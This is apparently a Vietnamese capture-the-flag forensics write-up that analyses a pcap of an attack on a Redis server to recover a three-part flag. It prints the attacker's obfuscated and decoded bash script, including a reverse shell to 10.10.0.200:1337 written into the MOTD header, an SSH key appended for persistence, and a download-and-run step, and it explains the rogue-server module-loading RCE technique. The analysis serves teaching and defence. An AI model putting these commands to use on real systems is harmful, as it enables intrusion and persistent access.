---
title: "RedTrails"
description: "Our SOC team detected a suspicious activity on one of our redis instance. Despite the fact it was password protected it seems that the attacker still obtained..."
pubDate: 2026-05-27
lang: vi
category: writeup
ctf: "HTB Forensics"
difficulty: "Medium"
tags:
  - "Writeup"
  - "Forensics"
  - "HTB"
  - "Medium"
cover: "/images/covers/htb.jpg"
---

### 1. Analysis
* **Given:** một file pcap tên `capture.pcap`
* **Description:** Đội SOC của chúng tôi phát hiện hoạt động đáng ngờ trên một Redis instance. Dù đã có mật khẩu bảo vệ nhưng có vẻ attacker vẫn chiếm được quyền truy cập vào nó. Chúng ta cần triển khai chiến lược khắc phục càng sớm càng tốt, và để làm được điều đó thì cần thu thập thêm thông tin về kiểu tấn công đã được sử dụng. NOTE: flag gồm ba phần.
* **Hints:**   
    * Không có gợi ý

### 2. Investigation
#### The second flag
File pcap khá nhỏ nên mình không tập trung lọc giao thức cụ thể nào trước cả.

Ngay ở vài gói đầu tiên, mình nhận ra giao thức `RESP`:

![](/images/posts/redtrails/pic1.png)

> * **RESP** (REdis Serialization Protocol): Giao thức chuẩn mà cơ sở dữ liệu `Redis` dùng để giao tiếp giữa client và server. Đây là giao thức đơn giản, dạng văn bản dễ đọc, giúp việc parse và phân tích dạng plain text khi soi gói tin rất thuận tiện.
> * **Redis** (Remote Dictionary Server): Hệ thống lưu trữ cấu trúc dữ liệu trong bộ nhớ (in-memory) mã nguồn mở. Khác với cơ sở dữ liệu quan hệ truyền thống, Redis dùng kiến trúc key-value `NoSQL`, cho phép truy xuất dữ liệu cực nhanh. Nó hoạt động hoàn toàn trên RAM và giao tiếp với client bằng giao thức `RESP`.

Follow `RESP` stream:

![](/images/posts/redtrails/pic2.png)

Bên dưới, attacker dùng `HGETALL` để lấy email và mật khẩu của một số user, bên trong thấy ngay phần thứ hai của flag:

![](/images/posts/redtrails/pic3.png)

Phần thứ hai của flag là: `_c0uld_0p3n_n3w`

#### The first flag
Trong cùng stream đó, ở cuối payload, ta thấy attacker dùng 3 công cụ khác nhau để tải file tên `VgLy8V0Zxo` từ `http://files.pypi-install.com/packages` rồi dùng `bash VgLy8V0Zxo` để chạy file khả nghi này:

![](/images/posts/redtrails/pic4.png)

Ở TCP stream tiếp theo, ta tìm thấy payload của file `VgLy8V0Zxo` này:

![](/images/posts/redtrails/pic5.png)

Script bị obfuscate nhưng ta có thể deobfuscate dễ dàng:
* Attacker khai báo rất nhiều biến.
* `x=$(eval "$Hc2$w$c$rQW$d$s$w$b$Hc2$v$xZp$f$w$V9z$rQW$L$U$xZp")` ghép lại câu lệnh thật của attacker:
  * Với một số biến rác và một số biến rỗng, payload thật chỉ là:

```bash
x=$(echo '==gCHF...' | rev | base64 -d)
``` 
* `eval "$N0q$x$Hc2$rQW"` để chạy lệnh, sau khi thay các biến rỗng thì chỉ còn:
```bash
eval "$x"
``` 

Chuỗi base64 bị đảo ngược được gán cho `$s`, dùng CyberChef mình giải mã được script độc hại:

![](/images/posts/redtrails/pic6.png)

```bash
#!/bin/bash

lhJVXukWibAFfkv() {
	ABvnz='ZWNobyAnYmFzaCAtYyAiYmFzaCAtaSA+JiAvZGV2L3R'
	QOPjH='jcC8xMC4xMC4wLjIwMC8xMzM3IDA+JjEiJyA+IC9'
	gQIxX='ldGMvdXBkYXRlLW1vdGQuZC8wMC1oZWFkZXIK'
    echo "$ABvnz$QOPjH$gQIxX" | base64 --decode | bash
}

x7KG0bvubT6dID2() {
	LQebW="ZWNobyAtZSAiXG5zc2gtcnNhIEFBQUFCM056YUMxeWMyRUFBQUFEQVFBQkFBQUNBUUM4VmtxOVVUS01ha0F4MlpxK1BuWk5jNm5ZdUVL"
	gVR7i="M1pWWHhIMTViYlVlQitlbENiM0piVkp5QmZ2QXVaMHNvbmZBcVpzeXE5Smc2L0tHdE5zRW10VktYcm9QWGh6RnVtVGdnN1oxTnZyVU52"
	bkzHk="bnFMSWNmeFRuUDErLzRYMjg0aHAwYkYyVmJJVGI2b1FLZ3pSZE9zOEd0T2FzS2FLMGsvLzJFNW8wUktJRWRyeDBhTDVIQk9HUHgwcDhH"
	q97up="ckdlNGtSS29Bb2tHWHdEVlQyMkxsQnlsUmtBNit4NmpadGQyZ1loQ01nU1owaU05UnlZN2s3SzEzdEhYekVrN09jaVVtZDUvWjdZdW9s"
	GYJan="bnQzQnlYOWErSWZMTUQvRlFOeTFCNERZaHNZNjJPN28yeFIwdnhrQkVwNVVoQkFYOGdPVEcwd2p6clVIeG1kVWltWGdpeTM5WVZaYVRK"
	HJj6A="UXdMQnR6SlMvL1loa2V3eUYvK0NQMEg3d0lLSUVybGY1V0ZLNXNrTFlPNnVLVnB4NmFrR1hZOEdBRG5QVTNpUEsvTXRCQytScVdzc2Rr"
	fD9Kc="R3FGSUE1eEcyRm4rS2xpZDlPYm0xdVhleEpmWVZqSk1PZnZ1cXRiNktjZ0xtaTV1UmtBNit4NmpadGQyZ1loQ01nU1owaU05UnlZN2s3"
	hpAgs="SzEzdEhYekVrN09jaVVtZDUvWjdZdW9sbnQzQnlYOWErSWxTeGFpT0FEMmlOSmJvTnVVSXhNSC85SE5ZS2Q2bWx3VXBvdnFGY0dCcVhp"
	FqOPN="emNGMjFieE5Hb09FMzFWZm94MmZxMnFXMzBCRFd0SHJyWWk3NmlMaDAyRmVySEVZSGRRQUFBMDhOZlVIeUN3MGZWbC9xdDZiQWdLU2Iw"
	CpJLT="Mms2OTFsY0RBbzVKcEVFek5RcHViMFg4eEpJdHJidz09SFRCe3IzZDE1XzFuNTc0bmMzNSIgPj4gfi8uc3NoL2F1dGhvcml6ZWRfa2V5"
	PIx1p="cw=="
	echo "$LQebW$gVR7i$bkzHk$q97up$GYJan$HJj6A$fD9Kc$hpAgs$FqOPN$CpJLT$PIx1p" | base64 --decode | bash
}

hL8FbEfp9L1261G() {
	lhJVXukWibAFfkv
	x7KG0bvubT6dID2
}

hL8FbEfp9L1261G
```

Script chỉ dùng base64 để encode payload thật, sau khi decode 2 hàm đã deobfuscate thì payload của chúng trông như sau:

```bash
lhJVXukWibAFfkv() {
    echo 'bash -c "bash -i >& /dev/tcp/10.10.0.200/1337 0>&1"' > /etc/update-motd.d/00-header
}

x7KG0bvubT6dID2() {
    echo -e "\nssh-rsa AAAAB3NzaC1yc2EAAAADAQA...trbw==HTB{r3d15_1n574nc35" >> ~/.ssh/authorized_keys
}
```

Đoạn script độc hại này làm 2 việc:
1. *Thiết lập reverse shell*: Attacker ghi đè file `00-header` trong `/etc/update-motd.d/`. Thư mục này chịu trách nhiệm tạo banner `Message of the Day` (MOTD) động mỗi khi có user đăng nhập qua SSH. Attacker cài reverse shell để mỗi lần admin hợp pháp đăng nhập thì shell sẽ tự chạy và kết nối ngược về C2 server của attacker tại `10.10.0.200:1337`.
2. Persistence: Attacker nối RSA public key của chúng vào file `~/.ssh/authorized_keys` của nạn nhân để duy trì quyền truy cập SSH vào máy.

Phần đầu của flag nằm ngay ở cuối RSA public key:

![](/images/posts/redtrails/pic7.png)

Phần đầu của flag là: `HTB{r3d15_1n574nc35`

#### The third flag
Stream tiếp theo cũng là kênh giao tiếp giữa Redis client và server, nơi attacker upload một module `.so` khả nghi lên database:

![](/images/posts/redtrails/pic8.png)

Đây là kỹ thuật khai thác `Redis Rogue Server` kinh điển. Thay vì truy vấn database thông thường, attacker lợi dụng tính năng nhân bản `SLAVEOF` để thả và nạp một module `.so` độc hại (`x10SPFHN.so`) nhằm đạt được `RCE`.

> **Redis Rogue Server exploit**: Kỹ thuật này khai thác lỗi authentication bypass trên `Redis` Server. Lỗ hổng cho phép attacker nạp một dynamic module và thực thi từ xa mà không cần xác thực. Một attacker từ xa không có quyền có thể khai thác bằng cách gửi TCP request tùy chỉnh tới hệ thống, dẫn tới thực thi mã từ xa (RCE) trên server mục tiêu.
> Source: [Redis Authentication Bypass Remote Code Execution](https://www.keysight.com/us/en/strikes/exploits/webapp/info/redis_unauthenticated_bypass_remote_code_execution.xml)
> Poc: [PoC](https://github.com/vulhub/redis-rogue-getshell)
 
Bên dưới, attacker tiếp tục thực thi lệnh qua RCE từ bước trước, nhưng response trả về từ server có vẻ đã bị mã hóa:

![](/images/posts/redtrails/pic9.png)

Tuy nhiên mình chưa rõ cơ chế mã hóa là gì nên kiểm tra các stream khác trước. Stream 6 tiết lộ quá trình đồng bộ nội bộ `Master-Slave synchronization` của stream 2:

![](/images/posts/redtrails/pic10.png)

Khi server nạn nhân nhận lệnh `SLAVEOF`, nó tự động khởi tạo tiến trình đồng bộ ngầm với rogue master của attacker:
1. Kiểm tra kết nối `PING`: Nạn nhân ping rogue master để kiểm tra còn sống không và nhận lại `+PONG`.
2. Thông báo khả năng `REPLCONF`: Nạn nhân thông báo port đang lắng nghe và các tính năng hỗ trợ.
3. Yêu cầu đồng bộ `PSYNC`: Nạn nhân gửi lệnh `PSYNC`, yêu cầu master gửi payload database để đồng bộ trạng thái.

Thông thường một Redis master hợp lệ sẽ phản hồi `+FULLRESYNC` kèm theo một bản snapshot `.rdb`. Tuy nhiên như mình đã nhắc ở trên, attacker đã chỉnh sửa server để nó truyền sang một file thực thi độc hại.

Giờ ta carve file malware này ra; vì không export trực tiếp được nên mình copy raw bytes của file thực thi này, dán vào [Hexedit](https://hexed.it/) để trích xuất:

![](/images/posts/redtrails/pic11.png)

![](/images/posts/redtrails/pic12.png)

![](/images/posts/redtrails/pic13.png)

Với malware vừa trích xuất, mình chạy `strings` và phát hiện 2 chuỗi trông giống AES key và IV:

![](/images/posts/redtrails/pic14.png)

Để chắc chắn hơn, mình mở file trong IDA; ở hàm `DoCommand`, giả thuyết của mình đã được xác nhận:

![](/images/posts/redtrails/pic15.png)

Giờ mình có thể decrypt các chuỗi hex đã mã hóa trong stream 2:

![](/images/posts/redtrails/pic16.png)

![](/images/posts/redtrails/pic17.png)

![](/images/posts/redtrails/pic18.png)

Mình tìm được phần cuối của flag: `_un3xp3c73d_7r41l5!}`

### 3. Solution
1. **Kết quả:** Flag là `HTB{r3d15_1n574nc35_c0uld_0p3n_n3w_un3xp3c73d_7r41l5!}`
